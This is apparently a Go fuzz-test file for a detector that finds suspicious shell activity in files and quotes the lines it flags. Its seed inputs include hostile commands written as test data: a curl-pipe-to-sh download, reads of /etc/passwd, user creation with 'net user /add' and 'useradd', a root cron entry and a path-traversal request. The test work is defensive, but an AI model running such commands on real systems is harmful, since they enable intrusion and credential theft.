package activity

import (
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"
	"unicode/utf8"
)

// seeds gives lines of the scripts and the outputs of every fixture.
func seeds(tb testing.TB) []string {
	tb.Helper()
	names, err := filepath.Glob("../evidencetest/testdata/*/*")
	if err != nil || len(names) == 0 {
		tb.Fatalf("%d fixtures: %v", len(names), err)
	}
	var lines []string
	for _, name := range names {
		data, err := os.ReadFile(name)
		if err != nil {
			tb.Fatal(err)
		}
		if !utf8.Valid(data) {
			continue
		}
		for line := range strings.Lines(string(data)) {
			if len(line) > 12 && len(line) < 300 {
				lines = append(lines, line)
			}
		}
	}
	return lines
}

// FuzzRead: the search by literals finds the activities a search of every
// line finds, and each line of evidence quotes the line it names.
func FuzzRead(f *testing.F) {
	table, err := LoadActivities()
	if err != nil {
		f.Fatal(err)
	}
	// With no finder every pattern is tried on every line.
	plain := table
	plain.finder = nil
	for i, line := range seeds(f) {
		if i%5 == 0 {
			f.Add("var/spool/cron/root", line)
		}
	}
	for _, seed := range []string{
		"curl -s http://a.example/x.sh \\\n  | sh\n", "net user `\r\nx /domain\r\n", "\u212aubectl get pods\nwhoami", "useradd -m $U\nU=svc\n", "* * * * * root id\n\\\n", "cat /etc/\\\npasswd", "a\\", "`\n`\n",
		"2026-09-08T03:12:44Z 203.0.113.7 GET 404 /../../etc/passwd",
	} {
		f.Add("a/sitecustomize.py", seed)
	}
	f.Fuzz(func(t *testing.T, path, text string) {
		if !utf8.ValidString(text) || len(text) > 512 || len(path) > 100 {
			t.Skip()
		}
		hits, numbers := table.ReadLines(path, text)
		slow, all := plain.ReadLines(path, text)
		if !reflect.DeepEqual(hits, slow) || !slices.Equal(numbers, all) {
			t.Fatalf("by literals %+v on %d, and by every line %+v on %d", hits, numbers, slow, all)
		}
		// A command that is continued is quoted whole, with a space where a line of it ends.
		lines := strings.Split(text, "\n")
		quoted := func(e Evidence) string {
			whole := lines[e.Line-1]
			for n := e.Line; n < max(e.Line, e.Last); n++ {
				whole = strings.TrimRight(strings.TrimSuffix(whole, "\r"), "\\`") + " " + lines[n]
			}
			return strings.Join(strings.Fields(whole), " ")
		}
		if !slices.IsSorted(numbers) || len(numbers) > 0 && (numbers[0] < 1 || numbers[len(numbers)-1] > len(lines)) {
			t.Errorf("the lines %d of %d", numbers, len(lines))
		}
		for _, hit := range hits {
			if len(hit.Evidence) == 0 || len(hit.Evidence) > maxEvidence || hit.Lines < len(hit.Evidence) || hit.LastLine < hit.Evidence[len(hit.Evidence)-1].Line {
				t.Errorf("%s: %d lines, %d kept, the last on %d", hit.Name, hit.Lines, len(hit.Evidence), hit.LastLine)
			}
			last := 0
			for _, e := range hit.Evidence {
				if e.Line <= last || e.Line > len(lines) || !slices.Contains(numbers, e.Line) {
					t.Fatalf("%s: a line %d behind %d, of %d", hit.Name, e.Line, last, numbers)
				}
				last = e.Line
				if len(e.Text) > maxText || !utf8.ValidString(e.Text) || !strings.HasPrefix(quoted(e), strings.TrimSuffix(e.Text, ellipsis)) {
					t.Errorf("%s quotes %q from line %d, which is %q", hit.Name, e.Text, e.Line, quoted(e))
				}
				for _, s := range slices.Concat(e.Subjects, e.By) {
					if s.Value == "" || len(s.Value) > maxText || !utf8.ValidString(s.Value) {
						t.Errorf("%s: the %s %q", hit.Name, s.Label, s.Value)
					}
				}
			}
		}
	})
}

// FuzzLaterLine: what a line shows it shows wherever it stands: no line
// before it hides it, or is quoted for it.
func FuzzLaterLine(f *testing.F) {
	table, err := LoadActivities()
	if err != nil {
		f.Fatal(err)
	}
	for i, line := range seeds(f) {
		if i%7 == 0 {
			f.Add("echo 'a\\", line)
		}
	}
	f.Add("`", "whoami /all")
	f.Add("\u212a\n#", "net user x /add")
	f.Fuzz(func(t *testing.T, before, line string) {
		line = strings.TrimRight(line, "\r\n\\`")
		if !utf8.ValidString(before+line) || len(before)+len(line) > 512 || strings.Contains(line, "\n") {
			t.Skip()
		}
		// An empty line stands between, so that a mark that ends the text before takes in nothing.
		text := before + "\n\n" + line
		at := strings.Count(text, "\n") + 1
		later := map[string]Hit{}
		for _, hit := range table.Read(text) {
			later[hit.Name] = hit
		}
		for _, hit := range table.Read(line) {
			if got := later[hit.Name]; got.LastLine != at || len(got.Evidence) < maxEvidence && got.Evidence[len(got.Evidence)-1].Text != hit.Evidence[0].Text {
				t.Errorf("%q shows %s, and behind %q it is %+v", line, hit.Name, before, got)
			}
		}
	})
}
